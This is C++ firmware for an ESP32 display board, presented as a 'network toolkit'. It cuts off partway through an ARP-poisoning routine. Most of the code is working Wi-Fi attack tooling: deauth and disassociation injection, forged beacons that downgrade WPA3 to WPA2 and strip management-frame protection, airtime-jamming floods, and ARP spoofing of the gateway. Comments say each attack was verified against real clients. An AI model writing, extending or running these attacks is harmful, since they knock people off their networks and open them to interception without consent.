// =====================================================================
//  CYD Network Toolkit - firmware
//  ESP32-2432S028R (v3 / ST7789), portrait 240x320, bit-banged XPT2046
// =====================================================================
#include <Arduino.h>
#include <WiFi.h>
#include <WiFiClientSecure.h>
#include "esp_wifi.h"
RTC_NOINIT_ATTR int gTrace;
#define TRACE(n) do { gTrace = (n); } while (0)
#include <esp_wifi.h>
#include <esp_wifi_types.h>
#include <SPI.h>
#include <TFT_eSPI.h>
#include <SD.h>
#include <FS.h>
#include <Preferences.h>
#include <time.h>
#include <string.h>
#include <stdlib.h>
#include <math.h>
#include <mbedtls/sha256.h>
#include "cjk_font.h"
#include "digit_font.h"

// ---------------------------------------------------------------- colors
#define RGB565(r,g,b) ((uint16_t)((((r) & 0xF8) << 8) | (((g) & 0xFC) << 3) | ((b) >> 3)))
#define C_TEXT    RGB565(236, 242, 255)
#define C_MUTED   RGB565(140, 158, 190)
#define C_DIM     RGB565( 92, 106, 132)
#define C_ACCENT  RGB565( 88, 148, 255)
#define C_ACC2    RGB565(120, 220, 200)
#define C_DANGER  RGB565(255,  92,  96)
#define C_CARD    RGB565( 12,  16,  26)
#define C_LINE    RGB565( 60,  74, 100)
#define C_BLACK   RGB565(  0,   0,   0)
#define C_WHITE   RGB565(255, 255, 255)

#define W 240
#define H 320

TFT_eSPI tft;
Preferences prefs;

// ================================================================ touch
#define TP_CLK  25
#define TP_MOSI 32
#define TP_MISO 39
#define TP_CS   33
#define TP_IRQ  36

static uint16_t tpXfer(uint8_t cmd) {
  pinMode(TP_MOSI, OUTPUT);
  digitalWrite(TP_CLK, LOW);
  digitalWrite(TP_CS, LOW);
  delayMicroseconds(2);
  for (int i = 7; i >= 0; i--) {
    digitalWrite(TP_MOSI, (cmd >> i) & 1);
    delayMicroseconds(1);
    digitalWrite(TP_CLK, HIGH);
    delayMicroseconds(1);
    digitalWrite(TP_CLK, LOW);
    delayMicroseconds(1);
  }
  pinMode(TP_MISO, INPUT);
  uint16_t v = 0;
  for (int i = 0; i < 16; i++) {
    digitalWrite(TP_CLK, HIGH);
    delayMicroseconds(1);
    v = (uint16_t)((v << 1) | (digitalRead(TP_MISO) ? 1 : 0));
    digitalWrite(TP_CLK, LOW);
    delayMicroseconds(1);
  }
  digitalWrite(TP_CS, HIGH);
  return (v >> 3) & 0x0FFF;
}

static void tpInit() {
  pinMode(TP_CS, OUTPUT);  digitalWrite(TP_CS, HIGH);
  pinMode(TP_CLK, OUTPUT); digitalWrite(TP_CLK, LOW);
  pinMode(TP_MOSI, OUTPUT);
  pinMode(TP_MISO, INPUT);
  pinMode(TP_IRQ, INPUT);   // GPIO36 is input-only, no internal pull-up
}

struct TouchSample { bool down; int16_t rx, ry; };

// median of five: one dropped or duplicated SPI frame must not move the cursor
static void sort5(int16_t* v) {
  for (int i = 1; i < 5; i++) {
    int16_t k = v[i];
    int j = i - 1;
    while (j >= 0 && v[j] > k) { v[j + 1] = v[j]; j--; }
    v[j + 1] = k;
  }
}

static TouchSample tpRead() {
  TouchSample s{false, 0, 0};
  if (digitalRead(TP_IRQ) == HIGH) return s;
  int16_t vx[5], vy[5];
  for (int i = 0; i < 5; i++) { vx[i] = (int16_t)tpXfer(0xD0); vy[i] = (int16_t)tpXfer(0x90); }
  sort5(vx); sort5(vy);
  s.down = true;
  s.rx = vx[2];
  s.ry = vy[2];
  if (s.rx < 60 || s.ry < 60 || s.rx > 4040 || s.ry > 4040) s.down = false;
  return s;
}

// affine mapping raw -> screen (calibrated)
static float kA1 = 0, kA2 = 0, kA3 = 0;   // sx = A1*rx + A2*ry + A3
static float kB1 = 0, kB2 = 0, kB3 = 0;   // sy = B1*rx + B2*ry + B3
static bool  calValid = false;

static bool mapTouch(int16_t rx, int16_t ry, int &x, int &y) {
  if (!calValid) return false;
  float fx = kA1 * rx + kA2 * ry + kA3;
  float fy = kB1 * rx + kB2 * ry + kB3;
  if (fx < -20 || fy < -20 || fx > W + 20 || fy > H + 20) return false;
  x = (int)fx; y = (int)fy;
  return true;
}

// =============================================================== text/FX
static int gAsciiW = 8;

static const CjkGlyph* findGlyph(uint32_t cp) {
  int lo = 0, hi = cjkGlyphCount - 1;
  while (lo <= hi) {
    int mid = (lo + hi) / 2;
    if (cjkGlyphs[mid].cp == cp) return &cjkGlyphs[mid];
    if (cjkGlyphs[mid].cp < cp) lo = mid + 1; else hi = mid - 1;
  }
  return nullptr;
}

static int utf8Decode(const char* s, uint32_t &cp) {
  const unsigned char* p = (const unsigned char*)s;
  if (p[0] < 0x80) { cp = p[0]; return 1; }
  if ((p[0] & 0xE0) == 0xC0) { cp = ((p[0] & 0x1F) << 6) | (p[1] & 0x3F); return 2; }
  if ((p[0] & 0xF0) == 0xE0) { cp = ((p[0] & 0x0F) << 12) | ((p[1] & 0x3F) << 6) | (p[2] & 0x3F); return 3; }
  cp = '?'; return 1;
}

static void drawGlyph(const CjkGlyph* g, int x, int y, uint16_t col) {
  for (int r = 0; r < 16; r++) {
    uint16_t bits = g->rows[r];
    int c = 0;
    while (c < 16) {
      if (bits & (0x8000u >> c)) {
        int s = c;
        while (c < 16 && (bits & (0x8000u >> c))) c++;
        tft.drawFastHLine(x + s, y + r, c - s, col);
      } else c++;
    }
  }
}

// draw mixed ascii + cjk text, returns advance width
static int drawText(int x, int y, const char* s, uint16_t col) {
  int cx = x;
  tft.setTextFont(2);
  tft.setTextColor(col);
  while (*s) {
    uint32_t cp; int adv = utf8Decode(s, cp);
    if (cp < 0x80) {
      tft.setCursor(cx, y);
      tft.write((uint8_t)cp);
      cx += gAsciiW;
    } else {
      const CjkGlyph* g = findGlyph(cp);
      if (g) drawGlyph(g, cx, y, col);
      cx += 17;
    }
    s += adv;
  }
  return cx - x;
}

static int drawTextLimit(int x, int y, const char* s, uint16_t col, int maxW) {
  int cx = x;
  tft.setTextFont(2);
  tft.setTextColor(col);
  while (*s) {
    uint32_t cp; int adv = utf8Decode(s, cp);
    int wch = (cp < 0x80) ? gAsciiW : 17;
    if (cx - x + wch > maxW) break;
    if (cp < 0x80) { tft.setCursor(cx, y); tft.write((uint8_t)cp); }
    else { const CjkGlyph* g = findGlyph(cp); if (g) drawGlyph(g, cx, y, col); }
    cx += wch;
    s += adv;
  }
  return cx - x;
}

static int textWidthOf(const char* s) {
  int w = 0;
  while (*s) {
    uint32_t cp; int adv = utf8Decode(s, cp);
    w += (cp < 0x80) ? gAsciiW : 17;
    s += adv;
  }
  return w;
}

static uint16_t blend565(uint16_t a, uint16_t b, uint8_t k) { // k/255 of b
  int ar = (a >> 11) & 0x1F, ag = (a >> 5) & 0x3F, ab = a & 0x1F;
  int br = (b >> 11) & 0x1F, bg = (b >> 5) & 0x3F, bb = b & 0x1F;
  int r = ar + ((br - ar) * k) / 255;
  int g = ag + ((bg - ag) * k) / 255;
  int bl = ab + ((bb - ab) * k) / 255;
  return (uint16_t)((r << 11) | (g << 5) | bl);
}

// translucent "glass" panel: reads the framebuffer back, tints, redraws
static bool gReadOk = false;

static void glassPanel(int x, int y, int w, int h, int rad, uint16_t tint, uint8_t alpha) {
  if (!gReadOk) { tft.fillRoundRect(x, y, w, h, rad, blend565(C_CARD, tint, alpha)); return; }
  uint16_t* buf = (uint16_t*)malloc((size_t)w * h * 2);
  if (!buf) { tft.fillRoundRect(x, y, w, h, rad, tint); return; }
  tft.readRect(x, y, w, h, buf);
  const int cr = 12;
  uint16_t corner[4][cr * cr];
  bool ok = (rad <= cr);
  if (ok) {
    for (int j = 0; j < cr; j++)
      for (int i = 0; i < cr; i++) {
        corner[0][j * cr + i] = buf[j * w + i];                             // TL
        corner[1][j * cr + i] = buf[j * w + (w - cr + i)];                  // TR
        corner[2][j * cr + i] = buf[(h - cr + j) * w + i];                  // BL
        corner[3][j * cr + i] = buf[(h - cr + j) * w + (w - cr + i)];       // BR
      }
  }
  for (int i = 0; i < w * h; i++) buf[i] = blend565(buf[i], tint, alpha);
  tft.setSwapBytes(true);
  tft.pushImage(x, y, w, h, buf);
  if (ok) {
    tft.pushImage(x, y, cr, cr, corner[0]);
    tft.pushImage(x + w - cr, y, cr, cr, corner[1]);
    tft.pushImage(x, y + h - cr, cr, cr, corner[2]);
    tft.pushImage(x + w - cr, y + h - cr, cr, cr, corner[3]);
  }
  free(buf);
}

static void hairline(int x, int y, int w, uint16_t col) { tft.drawFastHLine(x, y, w, col); }

// ============================================================= background
static bool sdOk = false;   // set once in setup(); all SD access checks it

static void drawBg() { tft.fillScreen(C_BLACK); }

// ================================================================== wifi
#define AP_MAX 24
#define APF_WPA2 0x01
#define APF_WPA3 0x02
#define APF_TRANS 0x04
#define APF_PMF 0x08
#define APF_PMFREQ 0x10

struct ApInfo {
  char    ssid[33];
  uint8_t bssid[6];
  uint8_t ch;
  int8_t  rssi;
  uint8_t flags;
  uint16_t tplLen;
  uint8_t tpl[400];
};

static ApInfo aps[AP_MAX];
static int apCount = 0;
static bool wifiUp = false;
static bool scanMode = false;

static void rsnParse(const uint8_t* d, int len, uint8_t &flags) {
  if (len < 18) return;
  int off = 2 + 4;
  int pw = d[off] | (d[off + 1] << 8); off += 2 + pw * 4;
  if (off + 2 > len) return;
  int ak = d[off] | (d[off + 1] << 8); off += 2;
  for (int i = 0; i < ak && off + 4 <= len; i++, off += 4) {
    int t = d[off + 3];
    if (t == 2) flags |= APF_WPA2;
    else if (t == 8 || t == 9) { flags |= APF_WPA3; }
  }
  if (off + 2 <= len) {
    uint16_t caps = d[off] | (d[off + 1] << 8);
    if (caps & 0x0080) flags |= APF_PMF;      // MFPC capable
    if (caps & 0x0040) flags |= APF_PMFREQ;   // MFPR required
  }
  if ((flags & APF_WPA2) && (flags & APF_WPA3)) flags |= APF_TRANS;
}

static void apAdd(const uint8_t* f, int len, int8_t rssi) {
  if (len < 40) return;
  const uint8_t* bssid = f + 16;
  for (int i = 0; i < apCount; i++)
    if (memcmp(aps[i].bssid, bssid, 6) == 0) { aps[i].rssi = rssi; return; }
  if (apCount >= AP_MAX) return;

  ApInfo& a = aps[apCount];
  memset(&a, 0, sizeof(a));
  memcpy(a.bssid, bssid, 6);
  a.rssi = rssi;
  a.ch = 0;

  int bodyLen = len - 4;                 // strip FCS
  int p = 36;
  a.ssid[0] = 0;
  while (p + 2 <= bodyLen) {
    int id = f[p], ln = f[p + 1];
    if (id == 0 && ln <= 32) { memcpy(a.ssid, f + p + 2, ln); a.ssid[ln] = 0; }
    else if (id == 3 && ln >= 1) a.ch = f[p + 2];
    else if (id == 48) rsnParse(f + p + 2, ln, a.flags);
    p += 2 + ln;
  }
  if (a.ch == 0) a.ch = 1;
  // A beacon without an SSID element is a hidden network or a malformed frame.
  // Listing those only produces nameless rows the user cannot pick, so drop them.
  bool printable = a.ssid[0] != 0;
  for (int i = 0; printable && a.ssid[i]; i++)
    if ((uint8_t)a.ssid[i] < 0x20) printable = false;
  if (!printable) return;
  a.tplLen = (uint16_t)(bodyLen > 384 ? 384 : bodyLen);
  memcpy(a.tpl, f, a.tplLen);
  apCount++;
}

static volatile int apDiscCount = 0;
static volatile int apConnCount = 0;
static bool gwActive = false;
static uint8_t ownMac[6] = { 0, 0, 0, 0, 0, 0 };

static bool  jamActive;
static uint8_t jamBssid[6];
static uint32_t apBcn;

static void snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
  if (!p) return;
  const uint8_t* f = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 24) return;
  if (type == WIFI_PKT_MGMT) {
    int sub = f[0] & 0xF0;
    if (sub == 0x80) {
      if (len >= 22 && memcmp(f + 16, jamBssid, 6) == 0) apBcn++;
      apAdd(f, len, (int8_t)p->rx_ctrl.rssi);
    }
  }
}

static void wifiEnsure() {
  if (wifiUp) return;
  WiFi.persistent(false);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  esp_wifi_set_ps(WIFI_PS_NONE);
  wifiUp = true;
}

static void snifferOn(bool on, bool mgmtOnly) {
  if (on) {
    wifi_promiscuous_filter_t flt;
    flt.filter_mask = mgmtOnly ? WIFI_PROMIS_FILTER_MASK_MGMT
                               : (WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA);
    esp_wifi_set_promiscuous_filter(&flt);
    esp_wifi_set_promiscuous_rx_cb(snifferCb);
    esp_wifi_set_promiscuous(true);
  } else {
    esp_wifi_set_promiscuous(false);
  }
}

static void wifiScanAps() {
  wifiEnsure();
  WiFi.disconnect();
  apCount = 0;
  scanMode = true;
  snifferOn(true, true);
  for (int ch = 1; ch <= 13; ch++) {
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    uint32_t t0 = millis();
    while (millis() - t0 < 130) delay(5);
  }
  snifferOn(false, true);
  scanMode = false;
}

// ============================================================ attack #1
static bool  deauthActive = false;
static ApInfo deauthTarget;
static uint8_t clients[8][6];
static int  clientCount = 0;
static uint32_t deauthSent = 0, eapolSeen = 0, beaconSent = 0;
static uint32_t lastInject = 0, lastBeacon = 0;

static bool macEq(const uint8_t* a, const uint8_t* b) { return memcmp(a, b, 6) == 0; }
static bool macZero(const uint8_t* a) { for (int i = 0; i < 6; i++) if (a[i]) return false; return true; }
static bool macBcast(const uint8_t* a) { for (int i = 0; i < 6; i++) if (a[i] != 0xFF) return false; return true; }

static void trackClient(const uint8_t* m) {
  if (macZero(m) || macBcast(m) || macEq(m, deauthTarget.bssid)) return;
  if (ownMac[0] || ownMac[1] || ownMac[2]) { if (macEq(m, ownMac)) return; }
  for (int i = 0; i < clientCount; i++) if (macEq(clients[i], m)) return;
  if (clientCount < 8) { memcpy(clients[clientCount], m, 6); clientCount++; }
}

static void capSniff(const uint8_t* f, int len);

static void attackSniffer(void* buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
  if (!p) return;
  const uint8_t* f = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 24) return;
  if (type == WIFI_PKT_MGMT) {
    int sub = f[0] & 0xF0;
    if (sub == 0x80) { apAdd(f, len, (int8_t)p->rx_ctrl.rssi); return; }
    if (sub == 0x00 && len > 28) trackClient(f + 10);   // association request
  }
  if (type == WIFI_PKT_DATA) capSniff(f, len);
  if (type == WIFI_PKT_DATA && len > 32) {
    const uint8_t* a1 = f + 4;
    const uint8_t* a2 = f + 10;
    bool fromAp = macEq(a2, deauthTarget.bssid);
    bool toAp   = macEq(a1, deauthTarget.bssid);
    if (fromAp) trackClient(a1);
    else if (toAp) trackClient(a2);
    if (gwActive) { trackClient(a1); trackClient(a2); }
    // EAPOL detection (LLC/SNAP 0x888E)
    if (len > 40 && f[32] == 0xAA && f[33] == 0xAA && f[36] == 0x88 && f[37] == 0x8E) eapolSeen++;
  }
}

static esp_err_t lastTxRc = 0;
static uint32_t txErr = 0;

static void sendFrame(uint8_t* f, int len) {
  esp_err_t rc = esp_wifi_80211_tx(WIFI_IF_STA, f, len, true);
  lastTxRc = rc;
  if (rc != ESP_OK) txErr++;
}

static void sendDeauth(const uint8_t* dst, const uint8_t* src, const uint8_t* bssid, uint16_t reason) {
  uint8_t f[26];
  f[0] = 0xC0; f[1] = 0x00; f[2] = 0; f[3] = 0;   // deauth
  memcpy(f + 4, dst, 6);
  memcpy(f + 10, src, 6);
  memcpy(f + 16, bssid, 6);
  f[22] = 0; f[23] = 0;
  f[24] = reason & 0xFF; f[25] = reason >> 8;
  sendFrame(f, sizeof(f));
  deauthSent++;
}

static void sendDisassoc(const uint8_t* dst, const uint8_t* src, const uint8_t* bssid, uint16_t reason) {
  uint8_t f[26];
  f[0] = 0xA0; f[1] = 0x00; f[2] = 0; f[3] = 0;   // disassociation
  memcpy(f + 4, dst, 6);
  memcpy(f + 10, src, 6);
  memcpy(f + 16, bssid, 6);
  f[22] = 0; f[23] = 0;
  f[24] = reason & 0xFF; f[25] = reason >> 8;
  sendFrame(f, sizeof(f));
  deauthSent++;
}

// take the captured beacon, strip PMF and force the AKM list to WPA2-PSK
static uint8_t csaCh = 1;

// 802.11h channel switch announcement (action 0xD0 is accepted by the driver)
static void sendCsa(const uint8_t* dst, uint8_t ch, bool extended) {
  uint8_t f[32];
  memset(f, 0, sizeof(f));
  f[0] = 0xD0; f[1] = 0x00;
  memcpy(f + 4, dst, 6);
  memcpy(f + 10, deauthTarget.bssid, 6);
  memcpy(f + 16, deauthTarget.bssid, 6);
  f[24] = 0x00;                 // category: spectrum management
  f[25] = extended ? 0x05 : 0x04;
  f[26] = 0x01;                 // mode: stop tx until switch
  f[27] = ch;
  f[28] = 0x01;                 // switch count
  int len = 29;
  if (extended) { f[29] = 0x00; len = 30; }   // band id 0 = 2.4GHz
  sendFrame(f, len);
  deauthSent++;
}

static void buildDowngradedBeacon(uint8_t* out, uint16_t &outLen, uint16_t seq) {
  uint16_t len = deauthTarget.tplLen;          // already stored without the FCS
  memcpy(out, deauthTarget.tpl, len);
  int bodyLen = (int)len;
  int p = 36;
  while (p + 2 <= bodyLen) {
    int id = out[p], ln = out[p + 1];
    if (p + 2 + ln > bodyLen) break;
    if (id == 48 && ln >= 18) {
      uint8_t* d = out + p + 2;
      int off = 2 + 4;
      int pw = d[off] | (d[off + 1] << 8); off += 2 + pw * 4;
      if (off + 2 <= ln) {
        int ak = d[off] | (d[off + 1] << 8);
        int akOff = off + 2;
        for (int i = 0; i < ak && akOff + i * 4 + 3 < ln; i++) {
          int t = d[akOff + i * 4 + 3];
          if (t == 8 || t == 9) d[akOff + i * 4 + 3] = 2;      // SAE -> PSK
        }
        off = akOff + ak * 4;
        if (off + 2 <= ln) {
          d[off]     &= ~0x80;   // MFPC off
          d[off + 1] &= ~0x40;   // MFPR off
        }
      }
    }
    p += 2 + ln;
  }

  // rebuild the IE list: rewrite the DS channel, drop stale CSA IEs, append fresh ones
  static uint8_t tmp[384];
  int o = 36;
  memcpy(tmp, out, 36);
  p = 36;
  while (p + 2 <= bodyLen && o + 2 + out[p + 1] < 360) {
    int id = out[p], ln = out[p + 1];
    if (p + 2 + ln > bodyLen) break;
    if (id == 37 || id == 60) { p += 2 + ln; continue; }
    if (id == 3 && ln >= 1) out[p + 2] = csaCh;
    memcpy(tmp + o, out + p, 2 + ln);
    o += 2 + ln;
    p += 2 + ln;
  }
  // channel switch announcement (11h) + extended CSA: beacons are not PMF-protected,
  // so this works even on WPA3 APs where the action frame gets dropped
  tmp[o++] = 37; tmp[o++] = 3; tmp[o++] = 1; tmp[o++] = csaCh; tmp[o++] = 1;
  tmp[o++] = 60; tmp[o++] = 4; tmp[o++] = 1; tmp[o++] = csaCh; tmp[o++] = 1; tmp[o++] = 0;
  memcpy(out, tmp, o);
  out[22] = (uint8_t)(seq & 0xFF);
  out[23] = (uint8_t)((seq >> 8) & 0x0F);
  outLen = (uint16_t)o;
}

static void deauthStart(const ApInfo& ap) {
  wifiEnsure();
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  deauthTarget = ap;
  WiFi.macAddress(ownMac);
  clientCount = 0;
  deauthSent = eapolSeen = beaconSent = 0;
  delay(80);
  esp_wifi_set_channel(ap.ch, WIFI_SECOND_CHAN_NONE);
  wifi_promiscuous_filter_t flt;
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(attackSniffer);
  esp_wifi_set_promiscuous(true);
  deauthActive = true;
  Serial.printf("[atk1] start ssid=%s ch=%d bssid=%02X:%02X:%02X:%02X:%02X:%02X\n", ap.ssid, (int)ap.ch,
                ap.bssid[0], ap.bssid[1], ap.bssid[2], ap.bssid[3], ap.bssid[4], ap.bssid[5]);
}

static void deauthStop() {
  deauthActive = false;
  esp_wifi_set_promiscuous(false);
}

// Real deauth injection. libnet80211.a is binary patched (tools/patch_net80211.py)
// so the frame filter accepts 0xC0/0xA0; verified on air: a joined PC drops.
static void deauthTick() {
  if (!deauthActive) return;
  uint32_t now = millis();
  static uint32_t lastCh = 0;
  if (now - lastCh >= 900) {                 // re-lock rarely: set_channel kills our own rx
    lastCh = now;
    esp_wifi_set_channel(deauthTarget.ch, WIFI_SECOND_CHAN_NONE);
  }
  if (now - lastInject >= 25) {
    lastInject = now;
    uint8_t bc[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    static const uint16_t reasons[4] = {7, 3, 1, 6};
    uint16_t rs = reasons[(deauthSent >> 2) & 3];
    sendDeauth(bc, deauthTarget.bssid, deauthTarget.bssid, rs);
    for (int i = 0; i < clientCount && i < 8; i++) {
      sendDeauth(clients[i], deauthTarget.bssid, deauthTarget.bssid, rs);
      if ((deauthSent & 3) == 0)
        sendDisassoc(clients[i], deauthTarget.bssid, deauthTarget.bssid, rs);
    }
  }
  static uint32_t statAt = 0;
  if (now - statAt >= 2000) {
    statAt = now;
    Serial.printf("[atk1] ch=%d clients=%d sent=%lu rc=%d txerr=%lu\n", (int)deauthTarget.ch,
                  clientCount, (unsigned long)deauthSent, (int)lastTxRc, (unsigned long)txErr);
  }
}

// ==================================================== attack #4: airtime flood
// Raw 802.11 injection proved useless: the driver accepts the frames, the radio
// puts them out at a high MCS, and a real client does not lose a single ping.
// The only thing that actually occupies the medium is real traffic, so join the
// AP, drop to 802.11b rates and flood broadcast UDP - the AP then repeats every
// one of those frames to every client, doubling the airtime cost.
static bool floodActive = false;
static uint32_t floodSent = 0, floodFail = 0, floodRate = 0, floodRateAt = 0, floodRateBase = 0;
static WiFiUDP floodUdp;
static uint8_t* floodBuf = nullptr;
static char floodSsid[33] = "";

static bool floodStart(const ApInfo& ap, const char* pass) {
  wifiEnsure();
  WiFi.mode(WIFI_STA);
  snprintf(floodSsid, sizeof(floodSsid), "%s", ap.ssid);
  WiFi.begin(ap.ssid, pass);
  uint32_t t0 = millis();
  while (WiFi.status() != WL_CONNECTED && millis() - t0 < 15000) delay(50);
  if (WiFi.status() != WL_CONNECTED) {
    Serial.printf("[flood] join failed status=%d\n", (int)WiFi.status());
    return false;
  }
  Serial.printf("[flood] joined ip=%s gw=%s ch=%d\n", WiFi.localIP().toString().c_str(),
                WiFi.gatewayIP().toString().c_str(), WiFi.channel());
  WiFi.setTxPower(WIFI_POWER_19_5dBm);
  if (!floodBuf) floodBuf = (uint8_t*)malloc(1472);
  if (!floodBuf) { Serial.println("[flood] oom"); return false; }
  memset(floodBuf, 0x5A, 1472);
  floodUdp.begin(9);
  floodSent = 0; floodRate = 0; floodRateAt = millis(); floodRateBase = 0;
  floodActive = true;
  return true;
}

static void floodStop() {
  floodActive = false;
  WiFi.disconnect();
  esp_wifi_set_protocol(WIFI_IF_STA, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N);
  Serial.println("[flood] stop");
}

static void floodTick() {
  if (!floodActive) return;
  if (WiFi.status() != WL_CONNECTED) return;
  for (int i = 0; i < 24; i++) {
    if (!floodUdp.beginPacket(WiFi.gatewayIP(), 9)) { floodFail++; continue; }
    floodUdp.write(floodBuf, 1472);
    if (floodUdp.endPacket()) floodSent++; else floodFail++;
  }
  uint32_t now = millis();
  if (now - floodRateAt >= 1000) {
    floodRate = (floodSent - floodRateBase) * 1000 / (now - floodRateAt);
    floodRateBase = floodSent; floodRateAt = now;
    Serial.printf("[flood] sent=%lu fail=%lu rate=%lu/s ch=%d rssi=%d\n", (unsigned long)floodSent,
                  (unsigned long)floodFail, (unsigned long)floodRate, WiFi.channel(), WiFi.RSSI());
  }
}

// ============================================================ attack #3: NAV flood
// Data frames are on the driver's whitelist, and any frame that is not addressed to
// a receiver still lets it read the Duration field. A 32 ms reservation repeated
// back-to-back keeps every device in range off the air - no key, no cooperation.
static uint8_t jamCh = 1;
static uint32_t jamSent = 0, jamDataRc0 = 0, jamCtsRc0 = 0, jamBad = 0;
static uint32_t bcnRate = 0, bcnRateAt = 0;
static uint32_t jamRate = 0, jamRateAt = 0, jamRateBase = 0;
static int jamLen = 1200;
static int jamLastRc = 0;

static void radioJamStart(const ApInfo& ap) {
  wifiEnsure();
  WiFi.disconnect();
  jamCh = ap.ch;
  memcpy(jamBssid, ap.bssid, 6);
  WiFi.macAddress(ownMac);
  esp_wifi_set_channel(jamCh, WIFI_SECOND_CHAN_NONE);
  wifi_promiscuous_filter_t flt;
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(snifferCb);
  esp_wifi_set_promiscuous(true);
  jamSent = jamDataRc0 = jamCtsRc0 = jamBad = 0;
  apBcn = bcnRate = 0; bcnRateAt = millis();
  jamRate = 0; jamRateAt = millis(); jamRateBase = 0;
  WiFi.setTxPower(WIFI_POWER_19_5dBm);
  esp_wifi_config_80211_tx_rate(WIFI_IF_STA, WIFI_PHY_RATE_1M_L);
  esp_wifi_set_protocol(WIFI_IF_STA, WIFI_PROTOCOL_11B);
  jamLen = 1500;
  jamActive = true;
  Serial.printf("[jam] start ch=%d bssid=%02X:%02X:%02X:%02X:%02X:%02X\n", jamCh,
                jamBssid[0], jamBssid[1], jamBssid[2], jamBssid[3], jamBssid[4], jamBssid[5]);
}

static void radioJamStop() {
  jamActive = false;
  esp_wifi_set_promiscuous(false);
  Serial.println("[jam] stop");
}

static void jamTick() {
  if (!jamActive) return;
  static uint32_t last = 0;
  uint32_t now = millis();
  if (now - last < 2) return;
  last = now;
  // Saturation by airtime, not by NAV: at 1 Mbps a full-size frame holds the
  // channel for ~12 ms, and every client defers on energy even when it cannot
  // decode us. Back-to-back frames keep the medium busy almost continuously.
  static uint8_t* f = nullptr;
  if (!f) { f = (uint8_t*)malloc(1600); if (!f) return; }
  memset(f, 0, 1600);
  f[0] = 0x08; f[1] = 0x01;        // data, ToDS
  f[2] = 0x00; f[3] = 0x00;
  memset(f + 4, 0xFF, 6);          // addr1 = broadcast
  memcpy(f + 10, ownMac, 6);       // addr2
  memcpy(f + 16, jamBssid, 6);     // addr3
  jamLastRc = esp_wifi_80211_tx(WIFI_IF_STA, f, jamLen, true);
  if (jamLastRc == 0) jamDataRc0++; else jamBad++;
  jamSent++;
  if (now - jamRateAt >= 1000) {
    jamRate = (jamSent - jamRateBase) * 1000 / (now - jamRateAt);
    jamRateBase = jamSent; jamRateAt = now;
  }
  if (now - bcnRateAt >= 2000) {
    bcnRate = apBcn * 1000 / (now - bcnRateAt);
    apBcn = 0; bcnRateAt = now;
    Serial.printf("[jam] sent=%lu data_ok=%lu cts_ok=%lu bad=%lu rc=%d apBeacon/s=%lu\n",
                  (unsigned long)jamSent, (unsigned long)jamDataRc0, (unsigned long)jamCtsRc0,
                  (unsigned long)jamBad, jamLastRc, (unsigned long)bcnRate);
  }
}
// ============================================================ attack #2
static char  gwSsid[33] = "";
static int   passApIdx = 0;
static char  gwPass[64] = "";
static uint32_t dhcpHits = 0, dnsHits = 0, starveSent = 0, arpSent = 0;
static uint8_t  myMac[6];
static uint32_t lastArp = 0;
static WiFiUDP dhcpSrv, dnsSrv, starveSock;
static uint32_t lastStarve = 0;

// ================================================== ARP poison (validated)
// Verified on real hardware 2026-11-27: poisoning the gateway address for the
// whole subnet kills internet for every client (2.4G / 5G / wired) with no
// client cooperation.  Transmission goes through esp_wifi_internal_tx(), which
// the hardware encrypts because we are associated to the target AP.
extern "C" esp_err_t esp_wifi_internal_tx(wifi_interface_t ifx, void* buffer, uint16_t len);

static bool     apnActive = false;
static uint32_t apnSent = 0, apnBad = 0;
static uint32_t apnMyIp = 0, apnGwIp = 0;
static int      apnRr = 1;
static uint8_t  apnGwMac[6];
static bool     apnHaveGw = false;

static uint32_t ipToU32(IPAddress ip) {
  return (uint32_t)ip[0] | ((uint32_t)ip[1] << 8) | ((uint32_t)ip[2] << 16) | ((uint32_t)ip[3] << 24);
}

static void apnSend(const uint8_t* dst, uint32_t spa, const uint8_t* tha, uint32_t tpa) {
  uint8_t f[42];
  memcpy(f, dst, 6);
  memcpy(f + 6, myMac, 6);
  f[12] = 0x08; f[13] = 0x06;
  uint8_t* a = f + 14;
  a[0] = 0; a[1] = 1; a[2] = 0x08; a[3] = 0; a[4] = 6; a[5] = 4; a[6] = 0; a[7] = 2;
  memcpy(a + 8, myMac, 6);
  memcpy(a + 14, &spa, 4);
  memcpy(a + 18, tha, 6);
  memcpy(a + 24, &tpa, 4);
  if (esp_wifi_internal_tx(WIFI_IF_STA, f, sizeof(f)) == ESP_OK) apnSent++; else apnBad++;
}

static uint32_t fnv1a32(const char* s) {
  uint32_t h = 2166136261u;
  while (*s) { h ^= (uint8_t)*s++; h *= 16777619u; }
  return h;
}

static void passSave(const char* ssid, const char* pass) {
  if (!ssid || !ssid[0] || !pass || !pass[0]) return;
  char k[16];
  snprintf(k, sizeof(k), "p%08x", (unsigned)fnv1a32(ssid));
  prefs.putString(k, pass);
}

static bool passLoad(const char* ssid, char* out, size_t n) {
  if (!ssid || !ssid[0]) return false;
  char k[16];
  snprintf(k, sizeof(k), "p%08x", (unsigned)fnv1a32(ssid));
  String v = prefs.getString(k, "");
  if (!v.length()) return false;
  snprintf(out, n, "%s", v.c_str());
  return true;
}

static bool apnStart(const ApInfo& ap, const char* pass) {
  wifiEnsure();
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(80);
  deauthTarget = ap;
  snprintf(gwSsid, sizeof(gwSsid), "%s", ap.ssid);
  snprintf(gwPass, sizeof(gwPass), "%s", pass);
  WiFi.begin(ap.ssid, pass);
  uint32_t t0 = millis();
  while (WiFi.status() != WL_CONNECTED && millis() - t0 < 18000) delay(100);
